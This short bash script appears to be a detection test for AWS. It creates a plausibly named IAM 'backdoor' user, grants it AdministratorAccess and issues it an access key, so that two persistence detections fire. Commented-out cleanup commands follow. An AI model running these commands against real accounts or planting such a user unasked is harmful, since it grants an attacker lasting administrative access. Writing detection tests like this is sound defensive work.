#!/usr/bin/env bash
# DET-029 (new admin IAM user) + DET-030 (access key for another user)
# T1136.003 / T1098.001
set -u
export AWS_PAGER=""
BACKDOOR="svc-backup-helper"   # a plausible-looking persistence user

aws iam create-user --user-name "$BACKDOOR"
aws iam attach-user-policy --user-name "$BACKDOOR" \
    --policy-arn arn:aws:iam::aws:policy/AdministratorAccess
aws iam create-access-key --user-name "$BACKDOOR"

# Cleanup (run after detection fires):
# aws iam delete-access-key --user-name "$BACKDOOR" --access-key-id <KEY>
# aws iam detach-user-policy --user-name "$BACKDOOR" \
#     --policy-arn arn:aws:iam::aws:policy/AdministratorAccess
# aws iam delete-user --user-name "$BACKDOOR"
